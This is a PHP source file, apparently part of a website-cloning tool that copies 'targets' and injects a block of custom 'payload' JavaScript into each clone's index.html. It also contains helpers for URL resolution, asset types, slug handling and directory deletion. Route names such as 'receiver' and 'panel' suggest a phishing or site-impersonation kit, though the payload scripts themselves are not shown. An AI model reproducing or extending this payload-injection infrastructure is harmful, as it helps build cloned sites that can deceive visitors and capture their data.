 * and by tools/rerender-targets.php to push a new payload block into
 * existing clones.
 */
function cloner_replace_payload_block(string $target_dir, array $payloads, string $original_url, string $custom_js): bool {
    $index_path = $target_dir . '/index.html';
    if (!is_file($index_path)) return false;
    $html = file_get_contents($index_path);
    if ($html === false) return false;

    $new_block = cloner_build_payload_block($payloads, $original_url, $custom_js);

    $pattern = '#\s*<!-- pershing payloads \(inlined\) -->.*?<!-- /pershing payloads -->\s*#s';
    if (preg_match($pattern, $html)) {
        $html = preg_replace($pattern, $new_block, $html, 1);
    } else if (preg_match('#</body\s*>#i', $html)) {
        $html = preg_replace('#</body\s*>#i', $new_block . '</body>', $html, 1);
    } else {
        $html .= $new_block;
    }

    return file_put_contents($index_path, $html, LOCK_EX) !== false;
}

/**
 * Wrap a JS source in a <script>...</script>, escaping any literal
 * `</script>` (which would prematurely close the wrapper).
 */
function cloner_wrap_inline_script(string $js): string {
    $safe = preg_replace('#</(script)#i', '<\\/$1', $js);
    return "<script>\n" . $safe . "\n</script>\n";
}

/* ------------------------------------------------------------------ *
 *  URL helpers
 * ------------------------------------------------------------------ */

/** Resolve a possibly-relative URL against a base. Returns null if not fetchable. */
function cloner_resolve_url(string $rel, string $base): ?string {
    $rel = trim($rel);
    if ($rel === '') return null;

    // Already an absolute http(s) URL.
    if (preg_match('#^https?://#i', $rel)) return $rel;

    // Any other explicit scheme (mailto:, tel:, javascript:, blob:, …) is not
    // fetchable — skip. (data:/# are handled by callers.)
    if (!str_starts_with($rel, '//') && preg_match('#^[a-z][a-z0-9+.\-]*:#i', $rel)) {
        return null;
    }

    // Protocol-relative.
    if (str_starts_with($rel, '//')) {
        $b = parse_url($base);
        return ($b['scheme'] ?? 'https') . ':' . $rel;
    }

    $b = parse_url($base);
    if (!$b || empty($b['host']) || empty($b['scheme'])) return null;

    $origin = $b['scheme'] . '://' . $b['host'] . (isset($b['port']) ? ':' . $b['port'] : '');

    // Query-only relative — keep the base path, swap the query.
    if ($rel[0] === '?') {
        return $origin . ($b['path'] ?? '/') . $rel;
    }

    if ($rel[0] === '/') {
        return $origin . cloner_normalize_path($rel);
    }

    // Relative to the current path's directory.
    $path = $b['path'] ?? '/';
    $slash = strrpos($path, '/');
    $dir   = $slash === false ? '/' : substr($path, 0, $slash + 1);
    return $origin . cloner_normalize_path($dir . $rel);
}

/** Collapse "." and ".." segments in a URL path (keeps leading/trailing slash). */
function cloner_normalize_path(string $p): string {
    $lead = str_starts_with($p, '/');
    $trail = str_ends_with($p, '/');
    $out = [];
    foreach (explode('/', $p) as $seg) {
        if ($seg === '' || $seg === '.') continue;
        if ($seg === '..') { array_pop($out); continue; }
        $out[] = $seg;
    }
    $np = ($lead ? '/' : '') . implode('/', $out);
    if ($trail && !str_ends_with($np, '/')) $np .= '/';
    return $np === '' ? '/' : $np;
}

/** Best-effort extension from URL path or content-type. */
function cloner_guess_extension(string $url, string $content_type): string {
    $path = parse_url($url, PHP_URL_PATH) ?: '';
    if ($path !== '' && preg_match('/\.([a-zA-Z0-9]{2,5})$/', $path, $m)) {
        return strtolower($m[1]);
    }
    $ct = strtolower(trim(explode(';', $content_type)[0]));
    static $map = [
        'text/css'                     => 'css',
        'application/javascript'       => 'js',
        'text/javascript'              => 'js',
        'application/x-javascript'     => 'js',
        'application/json'             => 'json',
        'image/png'                    => 'png',
        'image/jpeg'                   => 'jpg',
        'image/jpg'                    => 'jpg',
        'image/gif'                    => 'gif',
        'image/webp'                   => 'webp',
        'image/avif'                   => 'avif',
        'image/svg+xml'                => 'svg',
        'image/x-icon'                 => 'ico',
        'image/vnd.microsoft.icon'     => 'ico',
        'font/woff'                    => 'woff',
        'font/woff2'                   => 'woff2',
        'application/font-woff'        => 'woff',
        'application/font-woff2'       => 'woff2',
        'font/ttf'                     => 'ttf',
        'application/x-font-ttf'       => 'ttf',
        'font/otf'                     => 'otf',
        'application/x-font-otf'       => 'otf',
        'application/vnd.ms-fontobject'=> 'eot',
    ];
    if (isset($map[$ct])) return $map[$ct];

    // Generic image/font subtype fallback (e.g. image/heic → heic).
    if (preg_match('#^(?:image|font)/([a-z0-9.+\-]+)$#', $ct, $m)) {
        if ($m[1] === 'svg+xml') return 'svg';
        $sub = preg_replace('/[^a-z0-9]/', '', $m[1]);
        if ($sub !== '' && strlen($sub) <= 5) return $sub;
    }
    return '';
}

/* ------------------------------------------------------------------ *
 *  Slug + utility
 * ------------------------------------------------------------------ */

/**
 * Slugs that would collide with top-level routes / files / dirs and
 * therefore can never be used as a target slug.
 */
const CLONER_RESERVED_SLUGS = [
    'panel', 'login', 'logout', 'index', 'auth', 'config', 'settings',
    'receiver', 'api', 'lib', 'targets', 'assets', 'images', 'sounds',
    'log', 'router', 'admin', 'public', 'static', 'proxy', 'data',
];

/**
 * Validate a target slug.
 *  - 1–32 chars
 *  - lowercase letters, digits, dashes, underscores
 *  - must start and end with [a-z0-9]
 *  - cannot be a reserved word
 */
function cloner_valid_slug(string $slug): bool {
    $len = strlen($slug);
    if ($len < 1 || $len > 32) return false;
    if (!preg_match('/^[a-z0-9](?:[a-z0-9_-]*[a-z0-9])?$/', $slug)) return false;
    if (in_array($slug, CLONER_RESERVED_SLUGS, true)) return false;
    return true;
}

/** Random target slug like "tg_a7f3b2". Always passes cloner_valid_slug(). */
function cloner_new_slug(): string {
    return 'tg_' . substr(bin2hex(random_bytes(4)), 0, 6);
}

/**
 * Atomically rename a target's directory (i.e. change its slug).
 * Returns ['ok' => bool, 'error' => string|null].
 */
function cloner_rename_slug(string $targets_root, string $old_slug, string $new_slug): array {
    if (!cloner_valid_slug($new_slug)) {
        return ['ok' => false, 'error' => 'Invalid slug.'];
    }
    if ($old_slug === $new_slug) {
        return ['ok' => true,  'error' => null];
    }
    $old_dir = $targets_root . '/' . $old_slug;
    $new_dir = $targets_root . '/' . $new_slug;
    if (!is_dir($old_dir)) {
        return ['ok' => false, 'error' => 'Target not found.'];
    }
    if (file_exists($new_dir)) {
        return ['ok' => false, 'error' => 'A target with that slug already exists.'];
    }
    if (!@rename($old_dir, $new_dir)) {
        return ['ok' => false, 'error' => 'Failed to rename target directory.'];
    }

    // Update meta.json so it reflects the new slug.
    $meta_path = "$new_dir/meta.json";
    $meta = is_file($meta_path) ? json_decode((string) file_get_contents($meta_path), true) : null;
    if (is_array($meta)) {
        $meta['slug'] = $new_slug;
        @file_put_contents($meta_path, json_encode($meta, JSON_PRETTY_PRINT), LOCK_EX);
    }
    return ['ok' => true, 'error' => null];
}

/** Recursive directory delete (used by the targets API on delete). */
function cloner_rrmdir(string $dir): bool {
    if (!is_dir($dir)) return true;
    foreach (scandir($dir) ?: [] as $f) {
        if ($f === '.' || $f === '..') continue;
        $p = $dir . DIRECTORY_SEPARATOR . $f;
        is_dir($p) ? cloner_rrmdir($p) : @unlink($p);
    }
    return @rmdir($dir);
}
